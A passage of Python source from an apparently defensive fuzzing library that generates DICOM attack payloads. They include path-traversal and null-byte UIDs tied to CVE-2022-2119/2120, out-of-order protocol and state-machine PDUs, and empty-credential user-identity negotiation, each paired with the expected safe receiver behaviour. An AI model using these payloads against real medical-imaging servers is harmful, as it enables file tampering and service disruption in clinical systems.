                                   if payload_id == 'null_byte' else None,
                'dicom_ui_boundary': payload_id if payload_id in (
                    'null_byte', 'ui_pad_nul', 'overlong_uid') else None,
                'dicom_vm_boundary': payload_id if payload_id in (
                    'vm_first', 'vm_second') else None,
                'vm_separator': payload_id in ('vm_first', 'vm_second'),
                'null_byte_filename_truncation': payload_id in (
                    'null_byte', 'ui_pad_nul'),
                'overlong_uid': payload_id == 'overlong_uid',
                'attacker_controlled_extension': '.attacker'
                                                 if payload_id == 'null_byte'
                                                 else None,
                'extension_bypass': '.DCM suffix may be hidden behind embedded NUL'
                                    if payload_id in ('null_byte', 'ui_pad_nul')
                                    else None,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': value,
            },
        )

    @classmethod
    def dataset_only_sop_instance_uid_traversal(
            cls, payload_id: str = 'null_byte') -> AttackResult:
        """Path traversal in dataset SOP Instance UID only.

        This keeps the DIMSE command Affected SOP Instance UID benign so a
        receiver that compares command-vs-dataset UIDs must reject or sanitise
        the dataset value before any filesystem write.
        """
        value, note = cls._lookup(payload_id)
        ds = _injection_base_dataset()
        ds[0x00080018] = Element(0x0008, 0x0018, 'UI', value)
        return AttackResult(
            name=f'path_traversal_dataset_only_sop_uid_{payload_id}',
            category='path_traversal',
            payload=ds.encode(),
            description=f'Dataset SOP Instance UID carries a {note} while the '
                        'C-STORE command UID stays benign',
            expected_behavior='Receiver must reject mismatched unsafe UIDs or '
                              'sanitise before naming the received file',
            metadata={
                'cve': 'CVE-2022-2119',
                'cves': ['CVE-2022-2119', 'CVE-2022-2120'],
                'coverage_scope': 'dataset-sop-instance-uid-only',
                'target_field': '(0008,0018) SOP Instance UID',
                'dataset_sop_instance_uid': value,
                'command_sop_instance_uid': '1.2.3.4.5',
                'traversal_payload': value,
                'regression_case': 'null-byte-extension-bypass'
                                   if payload_id == 'null_byte' else None,
                'dicom_ui_boundary': payload_id if payload_id in (
                    'null_byte', 'ui_pad_nul', 'overlong_uid') else None,
                'dicom_vm_boundary': payload_id if payload_id in (
                    'vm_first', 'vm_second') else None,
                'vm_separator': payload_id in ('vm_first', 'vm_second'),
                'null_byte_filename_truncation': payload_id in (
                    'null_byte', 'ui_pad_nul'),
                'overlong_uid': payload_id == 'overlong_uid',
                'attacker_controlled_extension': '.attacker'
                                                 if payload_id == 'null_byte'
                                                 else None,
                'extension_bypass': '.DCM suffix may be hidden behind embedded NUL'
                                    if payload_id in ('null_byte', 'ui_pad_nul')
                                    else None,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @classmethod
    def file_meta_sop_instance_uid_traversal(
            cls, payload_id: str = 'null_byte') -> AttackResult:
        """Path traversal in illegal-on-network File Meta SOP Instance UID.

        Network C-STORE datasets should not contain group 0002 file meta, but
        this probes receivers that accidentally parse (0002,0003) and use it
        for storage naming anyway.
        """
        value, note = cls._lookup(payload_id)
        ds = _injection_base_dataset()
        ds._force_append(Element(0x0002, 0x0003, 'UI', value))
        return AttackResult(
            name=f'path_traversal_file_meta_sop_uid_{payload_id}',
            category='path_traversal',
            payload=ds.encode(),
            description=f'File Meta Media Storage SOP Instance UID carries a {note}',
            expected_behavior='Receiver must ignore illegal network file meta or '
                              'sanitise before naming the received file',
            metadata={
                'cve': 'CVE-2022-2119',
                'cves': ['CVE-2022-2119', 'CVE-2022-2120'],
                'coverage_scope': 'file-meta-sop-instance-uid',
                # The group-0002 element inside the Data Set is the attack:
                # PS3.5 forbids it on the network, and the question is whether
                # a receiver parses it anyway and names a file from it.
                'bug_class': 'file-meta-element-in-dataset',
                'target_field': '(0002,0003) Media Storage SOP Instance UID',
                'dataset_sop_instance_uid': '1.2.3.4.5',
                'traversal_payload': value,
                'regression_case': 'null-byte-extension-bypass'
                                   if payload_id == 'null_byte' else None,
                'dicom_ui_boundary': payload_id if payload_id in (
                    'null_byte', 'ui_pad_nul', 'overlong_uid') else None,
                'dicom_vm_boundary': payload_id if payload_id in (
                    'vm_first', 'vm_second') else None,
                'vm_separator': payload_id in ('vm_first', 'vm_second'),
                'null_byte_filename_truncation': payload_id in (
                    'null_byte', 'ui_pad_nul'),
                'overlong_uid': payload_id == 'overlong_uid',
                'attacker_controlled_extension': '.attacker'
                                                 if payload_id == 'null_byte'
                                                 else None,
                'extension_bypass': '.DCM suffix may be hidden behind embedded NUL'
                                    if payload_id in ('null_byte', 'ui_pad_nul')
                                    else None,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @classmethod
    def study_instance_uid_traversal(cls, payload_id: str = 'posix') -> AttackResult:
        """Path traversal in Study Instance UID - drives the per-study dir.

        Reached when storescp runs with --sort-on-study-uid (-su).
        """
        value, note = cls._lookup(payload_id)
        ds = _injection_base_dataset()
        ds[0x0020000D] = Element(0x0020, 0x000D, 'UI', value)
        return AttackResult(
            name=f'path_traversal_study_uid_{payload_id}',
            category='path_traversal',
            payload=ds.encode(),
            description=f'Study Instance UID carries a {note}',
            expected_behavior='storescp must sanitise path separators before '
                              'naming the per-study subdirectory',
            metadata={
                'cve': 'CVE-2022-2119',
                'requires_option': '--sort-on-study-uid (-su)',
                'target_field': '(0020,000D) Study Instance UID',
                'traversal_payload': value,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @classmethod
    def patient_name_traversal(cls, payload_id: str = 'posix') -> AttackResult:
        """Path traversal in Patient Name - drives the per-patient dir.

        Reached when storescp runs with --sort-on-patientname (-sp).
        """
        value, note = cls._lookup(payload_id)
        ds = _injection_base_dataset()
        ds[0x00100010] = Element(0x0010, 0x0010, 'PN', value)
        return AttackResult(
            name=f'path_traversal_patient_name_{payload_id}',
            category='path_traversal',
            payload=ds.encode(),
            description=f'Patient Name carries a {note}',
            expected_behavior='storescp must sanitise path separators before '
                              'naming the per-patient subdirectory',
            metadata={
                'cve': 'CVE-2022-2119',
                'requires_option': '--sort-on-patientname (-sp)',
                'target_field': '(0010,0010) Patient Name',
                'traversal_payload': value,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @classmethod
    def multi_field_storage_path_probe(cls) -> AttackResult:
        """Put one proof canary across every common storage-naming field.

        This is a benign proof-of-impact payload: a vulnerable receiver may
        write a DICOM object or storage directory under the canary path, while a
        partially sanitising receiver often leaves the canary text inside its
        storage root. Either outcome is easy to distinguish from generic import
        noise and identify in DUT-side filesystem monitoring.
        """
        root = cls._MULTI_FIELD_PROOF_ROOT
        overrides = {
            'SOPInstanceUID': f'{root}/sop-instance',
            'StudyInstanceUID': f'{root}/study-instance',
            'SeriesInstanceUID': f'{root}/series-instance',
            'PatientName': f'{root}/patient-name',
            'PatientID': 'CSCARE-PATH-PROOF',
        }
        ds = _injection_base_dataset()
        ds[0x00080018] = Element(0x0008, 0x0018, 'UI', overrides['SOPInstanceUID'])
        ds[0x0020000D] = Element(0x0020, 0x000D, 'UI', overrides['StudyInstanceUID'])
        ds[0x0020000E] = Element(0x0020, 0x000E, 'UI', overrides['SeriesInstanceUID'])
        ds[0x00100010] = Element(0x0010, 0x0010, 'PN', overrides['PatientName'])
        ds[0x00100020] = Element(0x0010, 0x0020, 'LO', overrides['PatientID'])
        return AttackResult(
            name='path_traversal_multi_field_storage_probe',
            category='path_traversal',
            payload=ds.encode(),
            description='SOP, Study, Series, and Patient fields carry the same '
                        'path traversal proof canary',
            expected_behavior='Receiver must reject the object or prove every '
                              'storage path is canonicalised inside the intended '
                              'root before filesystem writes occur',
            metadata={
                'cve': 'CVE-2022-2119',
                'cves': ['CVE-2022-2119', 'CVE-2022-2120'],
                'coverage_scope': 'multi-field-storage-path-proof',
                'target_fields': [
                    '(0008,0018) SOP Instance UID',
                    '(0020,000D) Study Instance UID',
                    '(0020,000E) Series Instance UID',
                    '(0010,0010) Patient Name',
                    '(0010,0020) Patient ID',
                ],
                'traversal_payload': root,
                'proof_canary_leaf': 'c-scare-traversal-proof',
                'expected_escape_prefixes': [
                    '/tmp/c-scare-traversal-proof',
                    '/var/tmp/c-scare-traversal-proof',
                ],
                'sanitized_storage_marker': 'c-scare-traversal-proof',
                'cstore_field_overrides': overrides,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': overrides['SOPInstanceUID'],
            },
        )

    @classmethod
    def stage2_series_db_copy_and_cmove_symlink_traversal(cls) -> AttackResult:
        """Dual-stage SOPInstanceUID traversal for temp-dir scan + DB copy + C-MOVE symlink.

        In multi-stage storage SCPs, an incoming C-STORE object may be
        first written to ``mSeriesDirectory->path() + "/" + SOPInstanceUID + ".DCM"``,
        then scanned inside ``mSeriesDirectory`` on association close and copied
        by the storage database importer to
        ``std::filesystem::path(location) / (instanceUID + ".dcm")``, and later
        referenced during subsequent study retrieval.
        Includes a complete image Pixel module so both stages accept the instance.
        """
        value = './../../tmp/c-scare-stage2-copy'
        ds = _injection_base_dataset()
        ds[0x00080018] = Element(0x0008, 0x0018, 'UI', value)
        ds = ds / Element(0x0028, 0x0002, 'US', 1)
        ds = ds / Element(0x0028, 0x0004, 'CS', 'MONOCHROME2')
        ds = ds / Element(0x0028, 0x0010, 'US', 4)
        ds = ds / Element(0x0028, 0x0011, 'US', 4)
        ds = ds / Element(0x0028, 0x0100, 'US', 8)
        ds = ds / Element(0x0028, 0x0101, 'US', 8)
        ds = ds / Element(0x0028, 0x0102, 'US', 7)
        ds = ds / Element(0x0028, 0x0103, 'US', 0)
        ds = ds / Element.raw(0x7FE00010, b'OB', b'\x00' * 16)
        return AttackResult(
            name='path_traversal_stage2_series_db_copy_and_cmove_symlink',
            category='path_traversal',
            payload=ds.encode(),
            description='Complete image dataset with ./../../ SOPInstanceUID '
                        'probing handleCSTORE temp write, storeSeriesToDB '
                        'copy_file, and DicomRetrieve create_symlink',
            expected_behavior='Receiver must canonicalize SOPInstanceUID at '
                              'temp write, DB import copy, and C-MOVE retrieve',
            metadata={
                'cve': 'CVE-2022-2119',
                'cves': ['CVE-2022-2119', 'CVE-2022-2120'],
                'coverage_scope': 'stage2-db-copy-and-cmove-symlink',
                'target_field': '(0008,0018) SOP Instance UID',
                'traversal_payload': value,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': value,
            },
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every path-traversal attack payload."""
        # SOP Instance UID always names the received file: full sweep.
        for pid, _value, _note in cls._TRAVERSAL_PAYLOADS:
            yield cls.sop_instance_uid_traversal(pid)
        yield cls.multi_field_storage_path_probe()
        yield cls.stage2_series_db_copy_and_cmove_symlink_traversal()
        # Filename source ambiguity: command-only, dataset-only, and illegal
        # file-meta variants for the highest-risk null-byte extension-bypass shape.
        yield cls.command_sop_instance_uid_traversal('null_byte')
        yield cls.dataset_only_sop_instance_uid_traversal('null_byte')
        yield cls.file_meta_sop_instance_uid_traversal('null_byte')
        # Study Instance UID names the per-study dir (needs -su).
        for pid in ('posix', 'windows', 'windows_absolute', 'absolute'):
            yield cls.study_instance_uid_traversal(pid)
        # Patient Name names the per-patient dir (needs -sp).
        for pid in ('posix', 'windows', 'windows_absolute', 'absolute'):
            yield cls.patient_name_traversal(pid)


# =============================================================================
# State Machine Attacks - DICOM state machine (Sta1-Sta13) violations
# =============================================================================

class StateMachineAttacks:
    """
    Attacks targeting the DICOM state machine (PS3.8 Chapter 9).

    Pure payload generators — no network I/O. Each method returns an
    AttackResult whose ``payload`` is the complete PDU bytes. Multi-step
    sequences store individual PDUs in ``metadata['steps']``.
    Use ``deliver.send_pdu`` or ``deliver.send_sequence`` to deliver.
    """

    @staticmethod
    def pdata_before_assoc() -> AttackResult:
        """P-DATA-TF before association (Sta1 violation)."""
        pdu_bytes = ProtocolAttacks.pdata_without_association().payload
        return AttackResult(
            name='pdata_before_assoc',
            category='state_machine',
            payload=pdu_bytes,
            description='P-DATA-TF in Sta1 (should only accept A-ASSOCIATE-RQ)',
            expected_behavior='Target should abort or ignore',
            metadata={
                'state': 'Sta1', 'reference': 'PS3.8 Table 9-10',
                'bug_class': 'unassociated-data',
            },
        )

    @staticmethod
    def release_before_assoc() -> AttackResult:
        """A-RELEASE-RQ before association."""
        pkt = DICOM() / A_RELEASE_RQ()
        pdu_bytes = raw(pkt)
        return AttackResult(
            name='release_before_assoc',
            category='state_machine',
            payload=pdu_bytes,
            description='A-RELEASE-RQ in Sta1',
            expected_behavior='Target should abort',
            metadata={
                'state': 'Sta1', 'reference': 'PS3.8 Table 9-10',
                'bug_class': 'unassociated-release',
            },
        )

    @staticmethod
    def double_association() -> AttackResult:
        """Two A-ASSOCIATE-RQ (second should fail)."""
        assoc_result = ProtocolAttacks.double_association()
        steps = assoc_result.metadata['steps']
        return AttackResult(
            name='sm_double_association',
            category='state_machine',
            payload=assoc_result.payload,
            description='Second A-ASSOCIATE-RQ in Sta6',
            expected_behavior='Target should abort on second RQ',
            metadata={'steps': steps},
        )

    @staticmethod
    def release_then_pdata() -> AttackResult:
        """A-RELEASE-RQ followed by P-DATA-TF."""
        assoc_result = ProtocolAttacks.double_association()
        assoc_pdu = assoc_result.metadata['steps'][0]

        release_pdu = raw(DICOM() / A_RELEASE_RQ())
        cmd = C_ECHO_RQ(message_id=1)
        pdv = PresentationDataValueItem(
            context_id=1,
            is_last=1, is_command=1,
            data=raw(cmd),
        )
        pdata_pdu = raw(DICOM() / P_DATA_TF(pdv_items=[pdv]))

        steps = [assoc_pdu, release_pdu, pdata_pdu]
        return AttackResult(
            name='release_then_pdata',
            category='state_machine',
            payload=assoc_pdu + release_pdu + pdata_pdu,
            description='P-DATA-TF after A-RELEASE-RQ',
            expected_behavior='Target should abort',
            metadata={'steps': steps},
        )

    @staticmethod
    def incomplete_fragment() -> AttackResult:
        """Partial P-DATA marked as 'not last', then close."""
        assoc_result = ProtocolAttacks.double_association()
        assoc_pdu = assoc_result.metadata['steps'][0]

        pdv = PresentationDataValueItem(
            context_id=1,
            is_last=0, is_command=0,  # Not last, not command
            data=b'partial data here',
        )
        pdata = raw(DICOM() / P_DATA_TF(pdv_items=[pdv]))

        steps = [assoc_pdu, pdata]
        return AttackResult(
            name='incomplete_fragment',
            category='state_machine',
            payload=assoc_pdu + pdata,
            description='Partial P-DATA-TF then close',
            expected_behavior='Target should handle incomplete transfer',
            metadata={'steps': steps},
        )

    # -------------------------------------------------------------------------
    # Post-teardown transitions: bytes that arrive after the association is over
    # -------------------------------------------------------------------------

    @staticmethod
    def _assoc_pdu() -> bytes:
        return raw_associate_rq(
            'STORESCP', 'C-SCARE-FZ', VERIFICATION_SOP_CLASS_UID)

    @staticmethod
    def _echo_pdata(message_id: int = 1, context_id: int = 1,
                    is_last: int = 1, is_command: int = 1) -> bytes:
        pdv = PresentationDataValueItem(
            context_id=context_id, is_last=is_last, is_command=is_command,
            data=raw(C_ECHO_RQ(message_id=message_id)),
        )
        return raw(DICOM() / P_DATA_TF(pdv_items=[pdv]))

    @staticmethod
    def _abort_pdu(source: int = 0, reason: int = 0) -> bytes:
        return raw(DICOM() / A_ABORT(source=source, reason_diag=reason))

    @classmethod
    def abort_then_pdata(cls) -> AttackResult:
        """Keep sending after A-ABORT.

        A-ABORT returns both sides to Sta1 immediately (PS3.8 9.2.3), so the
        P-DATA-TF that follows belongs to no association. A target that keeps
        the connection's parsing context alive after abort processes it
        anyway.
        """
        steps = [cls._assoc_pdu(), cls._abort_pdu(), cls._echo_pdata()]
        return AttackResult(
            name='sm_abort_then_pdata',
            category='state_machine',
            payload=b''.join(steps),
            description='P-DATA-TF sent after the requestor issues A-ABORT',
            expected_behavior='Target must discard the connection at A-ABORT and '
                              'process nothing that follows',
            metadata={'steps': steps, 'state': 'Sta1 after abort',
                      'reference': 'PS3.8 9.2.3',
                      'bug_class': 'post-abort-processing'},
        )

    @classmethod
    def pdata_after_release_rp(cls) -> AttackResult:
        """Data after release is complete."""
        steps = [cls._assoc_pdu(), raw_release_rq(), cls._echo_pdata(message_id=2)]
        return AttackResult(
            name='sm_pdata_after_release_rp',
            category='state_machine',
            payload=b''.join(steps),
            description='P-DATA-TF after A-RELEASE-RQ, i.e. once release is under way',
            expected_behavior='Target should abort rather than service data during '
                              'or after release (Sta7/Sta13)',
            metadata={'steps': steps, 'state': 'Sta7',
                      'reference': 'PS3.8 Table 9-10',
                      'bug_class': 'post-release-processing'},
        )

    @classmethod
    def release_collision(cls) -> AttackResult:
        """Two A-RELEASE-RQs, the collision case of PS3.8 9.3.7.

        Release collision is a real but rarely exercised branch: both sides
        request release at once and the requestor must wait for A-RELEASE-RP
        while the acceptor's own A-RELEASE-RQ is in flight.
        """
        steps = [cls._assoc_pdu(), raw_release_rq(), raw_release_rq()]
        return AttackResult(
            name='sm_release_collision',
            category='state_machine',
            payload=b''.join(steps),
            description='Second A-RELEASE-RQ while the first is unanswered',
            expected_behavior='Target should follow the release-collision rules '
                              'or abort, not double-free the association',
            metadata={'steps': steps, 'state': 'Sta7',
                      'reference': 'PS3.8 9.3.7',
                      'bug_class': 'release-collision'},
        )

    # -------------------------------------------------------------------------
    # Role reversal: acceptor PDUs sent by the requestor
    # -------------------------------------------------------------------------

    @classmethod
    def associate_ac_from_requestor(cls) -> AttackResult:
        """The requestor sends A-ASSOCIATE-AC, which only an acceptor may send.

        An SCP that shares one PDU dispatch table between both roles will
        parse an AC it can never legitimately receive.
        """
        ac_pdu = raw(DICOM() / A_ASSOCIATE_AC(
            called_ae_title='STORESCP', calling_ae_title='C-SCARE-FZ'))
        steps = [ac_pdu]
        return AttackResult(
            name='sm_associate_ac_from_requestor',
            category='state_machine',
            payload=ac_pdu,
            description='A-ASSOCIATE-AC sent by the association requestor in Sta1',
            expected_behavior='An acceptor must reject a PDU only it is allowed '
                              'to send',
            metadata={'steps': steps, 'state': 'Sta1',
                      'reference': 'PS3.8 Table 9-10',
                      'bug_class': 'role-confusion'},
        )

    @classmethod
    def release_rp_from_requestor(cls) -> AttackResult:
        """A-RELEASE-RP sent by the requestor, which only an acceptor may send."""
        rp_pdu = raw(DICOM() / A_RELEASE_RP())
        steps = [cls._assoc_pdu(), rp_pdu]
        return AttackResult(
            name='sm_release_rp_from_requestor',
            category='state_machine',
            payload=b''.join(steps),
            description='A-RELEASE-RP sent by the requestor in Sta6',
            expected_behavior='Target should abort on a response PDU it never '
                              'requested',
            metadata={'steps': steps, 'state': 'Sta6',
                      'reference': 'PS3.8 Table 9-10',
                      'bug_class': 'role-confusion'},
        )

    # -------------------------------------------------------------------------
    # PDV-level framing inside an otherwise valid association
    # -------------------------------------------------------------------------

    @classmethod
    def data_pdv_before_command_pdv(cls) -> AttackResult:
        """A data-set PDV with no command PDV ahead of it.

        PS3.7 6.3.1: every DIMSE message is a command set optionally followed
        by a data set. A data PDV that arrives first has no command context to
        be interpreted against.
        """
        ds = _injection_base_dataset()
        pdv = PresentationDataValueItem(
            context_id=1, is_last=1, is_command=0,
            data=ds.encode(implicit_vr=True))
        pdata = raw(DICOM() / P_DATA_TF(pdv_items=[pdv]))
        steps = [cls._assoc_pdu(), pdata]
        return AttackResult(
            name='sm_data_pdv_before_command_pdv',
            category='state_machine',
            payload=b''.join(steps),
            description='Data-set PDV arrives with no preceding command-set PDV',
            expected_behavior='Target must require a command set before a data '
                              'set (PS3.7 6.3.1)',
            metadata={'steps': steps, 'reference': 'PS3.7 6.3.1',
                      'bug_class': 'dimse-message-ordering'},
        )

    @classmethod
    def unterminated_command_fragment(cls) -> AttackResult:
        """Command PDVs that never set the last-fragment flag.

        Each fragment says more is coming, so a target that buffers until the
        last flag arrives accumulates without bound on a single association.
        """
        fragments = []
        for _ in range(8):
            pdv = PresentationDataValueItem(
                context_id=1, is_last=0, is_command=1,
                data=raw(C_ECHO_RQ(message_id=1))[:16])
            fragments.append(raw(DICOM() / P_DATA_TF(pdv_items=[pdv])))
        steps = [cls._assoc_pdu()] + fragments
        return AttackResult(
            name='sm_unterminated_command_fragment',
            category='state_machine',
            payload=b''.join(steps),
            description='Eight command PDVs, none marked last, then silence',
            expected_behavior='Target should bound reassembly buffers and time '
                              'out an unterminated DIMSE message',
            metadata={'steps': steps, 'fragment_count': 8,
                      'reference': 'PS3.8 9.3.5',
                      'bug_class': 'unbounded-reassembly'},
        )

    @classmethod
    def interleaved_context_ids(cls) -> AttackResult:
        """One message's fragments interleaved with another context's.

        PS3.8 9.3.5 forbids interleaving PDVs of different presentation
        contexts inside a message. A target keying reassembly on the
        connection rather than the context ID will splice them together.
        """
        first = PresentationDataValueItem(
            context_id=1, is_last=0, is_command=1,
            data=raw(C_ECHO_RQ(message_id=1))[:12])
        other = PresentationDataValueItem(
            context_id=3, is_last=0, is_command=1,
            data=raw(C_ECHO_RQ(message_id=2))[:12])
        tail = PresentationDataValueItem(
            context_id=1, is_last=1, is_command=1,
            data=raw(C_ECHO_RQ(message_id=1))[12:])
        steps = [
            cls._assoc_pdu(),
            raw(DICOM() / P_DATA_TF(pdv_items=[first])),
            raw(DICOM() / P_DATA_TF(pdv_items=[other])),
            raw(DICOM() / P_DATA_TF(pdv_items=[tail])),
        ]
        return AttackResult(
            name='sm_interleaved_context_ids',
            category='state_machine',
            payload=b''.join(steps),
            description='PDVs for presentation context 3 interleave the fragments '
                        'of a message on context 1',
            expected_behavior='Reassembly must be per presentation context; '
                              'interleaving should abort (PS3.8 9.3.5)',
            metadata={'steps': steps, 'reference': 'PS3.8 9.3.5',
                      'bug_class': 'cross-context-reassembly'},
        )

    @classmethod
    def concurrent_association_pool_race(cls, workers: int = 10) -> AttackResult:
        """Parallel associations racing DcmSCPPool worker threads and oflog.

        Targets DCMTK 3.6.6 ``DcmSCPPool`` / ``DcmThreadSCP`` (`MaxConnections=10`
        in ``DicomServer.cpp:69``) and ``dcmtk::log4cplus`` ``OFString::assign``
        concurrent logging races (``multithread-scu-backtrace.txt``).
        """
        steps = [
            cls._assoc_pdu(),
            cls._echo_pdata(),
            raw(DICOM() / A_RELEASE_RQ()),
        ]
        return AttackResult(
            name='sm_concurrent_association_pool_race',
            category='state_machine',
            payload=b''.join(steps),
            description=f'{workers} concurrent associations racing DcmSCPPool '
                        'worker threads and oflog OFString logging',
            expected_behavior='Multi-threaded SCP pool and logger must handle '
                              'simultaneous associations without heap corruption',
            metadata={'steps': steps, 'concurrent_workers': workers,
                      'reference': 'DCMTK DcmSCPPool / oflog concurrency',
                      'bug_class': 'thread-pool-logging-race'},
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every state machine attack payload."""
        yield cls.pdata_before_assoc()
        yield cls.release_before_assoc()
        yield cls.double_association()
        yield cls.release_then_pdata()
        yield cls.incomplete_fragment()
        yield cls.abort_then_pdata()
        yield cls.pdata_after_release_rp()
        yield cls.release_collision()
        yield cls.associate_ac_from_requestor()
        yield cls.release_rp_from_requestor()
        yield cls.data_pdv_before_command_pdv()
        yield cls.unterminated_command_fragment()
        yield cls.interleaved_context_ids()
        yield cls.concurrent_association_pool_race()


# =============================================================================
# CVE Attacks - CVE-specific reproductions
# =============================================================================

ICSMA_26_181_01 = 'ICSMA-26-181-01'




def _cfind_pdata_bytes(identifier: Dataset,
                       sop_class_uid: str = MODALITY_WORKLIST_FIND_SOP_CLASS_UID,
                       message_id: int = 1,
                       implicit_vr: bool = True) -> bytes:
    identifier_bytes = identifier.encode(implicit_vr=implicit_vr)
    cmd = C_FIND_RQ(
        affected_sop_class_uid=sop_class_uid,
        message_id=message_id,
        priority=0x0000,
    )
    cmd_pdv = PresentationDataValueItem(
        context_id=1,
        is_last=1,
        is_command=1,
        data=raw(cmd),
    )
    data_pdv = PresentationDataValueItem(
        context_id=1,
        is_last=1,
        is_command=0,
        data=identifier_bytes,
    )
    return raw(DICOM() / P_DATA_TF(pdv_items=[cmd_pdv, data_pdv]))


def _cstore_pdata_bytes(dataset: Optional[bytes],
                        sop_class_uid: str = SECONDARY_CAPTURE_SOP_CLASS_UID,
                        sop_instance_uid: str = '1.2.3.4.5',
                        message_id: int = 1,
                        priority: int = 0x0002,
                        data_set_type: int = 0x0000,
                        move_originator_ae_title: Optional[str] = None,
                        move_originator_message_id: Optional[int] = None) -> bytes:
    kwargs = {
        'affected_sop_class_uid': sop_class_uid,
        'affected_sop_instance_uid': sop_instance_uid,
        'message_id': message_id,
        'priority': priority,
        'data_set_type': data_set_type,
    }
    if move_originator_ae_title is not None:
        kwargs['move_originator_ae_title'] = move_originator_ae_title
    if move_originator_message_id is not None:
        kwargs['move_originator_message_id'] = move_originator_message_id

    cmd = C_STORE_RQ(**kwargs)
    pdv_items = [PresentationDataValueItem(
        context_id=1,
        is_last=1,
        is_command=1,
        data=raw(cmd),
    )]
    if dataset is not None:
        pdv_items.append(PresentationDataValueItem(
            context_id=1,
            is_last=1,
            is_command=0,
            data=dataset,
        ))
    return raw(DICOM() / P_DATA_TF(pdv_items=pdv_items))


def _cstore_sequence_bytes(dataset: Optional[bytes], **kwargs) -> Tuple[bytes, List[bytes]]:
    assoc = raw_associate_rq(
        'STORESCP', 'C-SCARE-FZ',
        kwargs.get('sop_class_uid', SECONDARY_CAPTURE_SOP_CLASS_UID))
    pdata = _cstore_pdata_bytes(dataset, **kwargs)
    release = raw_release_rq()
    steps = [assoc, pdata, release]
    return b''.join(steps), steps


def _icsma_metadata(cve: str,
                    cwe: str,
                    blackbox_driver: str,
                    greybox_driver: str,
                    target: str) -> Dict[str, Any]:
    return {
        'cve': cve,
        'advisory': ICSMA_26_181_01,
        'cwe': cwe,
        'coverage_mode': 'both',
        'blackbox_driver': blackbox_driver,
        'greybox_driver': greybox_driver,
        'target': target,
    }


# =============================================================================
# Negotiation Attacks - A-ASSOCIATE user-information sub-item abuse (PS3.7 D.3)
# =============================================================================

# User Information sub-item types, PS3.7 Annex D.3.3.
_ITEM_MAX_LENGTH = 0x51
_ITEM_IMPLEMENTATION_CLASS_UID = 0x52
_ITEM_ASYNC_OPERATIONS_WINDOW = 0x53
_ITEM_ROLE_SELECTION = 0x54
_ITEM_IMPLEMENTATION_VERSION = 0x55
_ITEM_SOP_EXTENDED_NEGOTIATION = 0x56
_ITEM_SOP_COMMON_EXTENDED_NEGOTIATION = 0x57
_ITEM_USER_IDENTITY_RQ = 0x58

# User Identity types, PS3.7 D.3.3.7.1. Types 3-5 hand attacker-controlled
# bytes to a ticket, XML, or JWT parser respectively - parsers that sit in
# front of authentication and are rarely reached by conformance testing.
USER_IDENTITY_USERNAME = 1
USER_IDENTITY_USERNAME_PASSCODE = 2
USER_IDENTITY_KERBEROS = 3
USER_IDENTITY_SAML = 4
USER_IDENTITY_JWT = 5


def _user_identity_bytes(identity_type: int,
                         primary: bytes,
                         secondary: bytes = b'',
                         positive_response: int = 1,
                         declared_primary_len: Optional[int] = None,
                         declared_secondary_len: Optional[int] = None) -> bytes:
    """Build a User Identity Negotiation sub-item (PS3.7 D.3.3.7).

    ``declared_*_len`` override the length prefixes without changing the bytes
    that follow, which is how a length-versus-content disagreement is
    expressed on the wire.
    """
    primary_len = len(primary) if declared_primary_len is None else declared_primary_len
    secondary_len = len(secondary) if declared_secondary_len is None else declared_secondary_len
    body = struct.pack('!BB', identity_type & 0xFF, positive_response & 0xFF)
    body += struct.pack('!H', primary_len & 0xFFFF) + primary
    body += struct.pack('!H', secondary_len & 0xFFFF) + secondary
    return raw_item(_ITEM_USER_IDENTITY_RQ, body)


def _baseline_user_info(extra: bytes) -> bytes:
    """User Information carrying the mandatory items plus ``extra``.

    Keeping Maximum Length and Implementation Class UID valid isolates the
    sub-item under test: a rejection then means the target rejected *that*
    item, not an otherwise unusable association request.
    """
    payload = raw_item(_ITEM_MAX_LENGTH, struct.pack('!I', 16384))
    payload += raw_item(_ITEM_IMPLEMENTATION_CLASS_UID,
                           IMPLEMENTATION_CLASS_UID.encode('ascii'))
    return payload + extra


def _negotiation_rq(extra_user_info: bytes,
                    abstract_syntax: str = CT_IMAGE_STORAGE_SOP_CLASS_UID) -> bytes:
    return raw_associate_rq(
        'STORESCP', 'C-SCARE-FZ', abstract_syntax,
        user_info_payload=_baseline_user_info(extra_user_info))


def _negotiation_metadata(scope: str, item_type: int, **extra) -> Dict[str, Any]:
    metadata = {
        'coverage_scope': scope,
        'user_information_item_type': f'0x{item_type:02X}',
        'target_role': 'scp-server',
        'delivery': 'raw-pdu',
        'reference': 'PS3.7 Annex D.3.3',
    }
    metadata.update(extra)
    return metadata


class NegotiationAttacks:
    """
    A-ASSOCIATE User Information sub-item abuse (PS3.7 Annex D.3.3).

    Association negotiation is parsed *before* any DIMSE service runs and
    before most access control, so a defect here is reachable by an
    unauthenticated peer that never completes an association. User Identity
    Negotiation is the notable one: many deployments treat it as the
    authentication boundary, and types 3-5 hand attacker-controlled bytes to
    a Kerberos, XML, or JWT parser.

    Every payload is a single complete A-ASSOCIATE-RQ; deliver with
    ``deliver.send_pdu``. The mandatory user-information items stay valid so a
    rejection is attributable to the sub-item under test.
    """

    # -------------------------------------------------------------------------
    # User Identity Negotiation (0x58) - the authentication surface
    # -------------------------------------------------------------------------

    @staticmethod
    def user_identity_empty_credentials() -> AttackResult:
        """Username+passcode identity with both fields empty."""
        payload = _negotiation_rq(_user_identity_bytes(
            USER_IDENTITY_USERNAME_PASSCODE, b'', b''))
        return AttackResult(
            name='negotiation_user_identity_empty_credentials',
            category='negotiation',
            payload=payload,
            description='User Identity type 2 (username+passcode) with both fields empty',
            expected_behavior='Target must not treat empty credentials as an '
                              'authenticated identity',
            metadata=_negotiation_metadata(
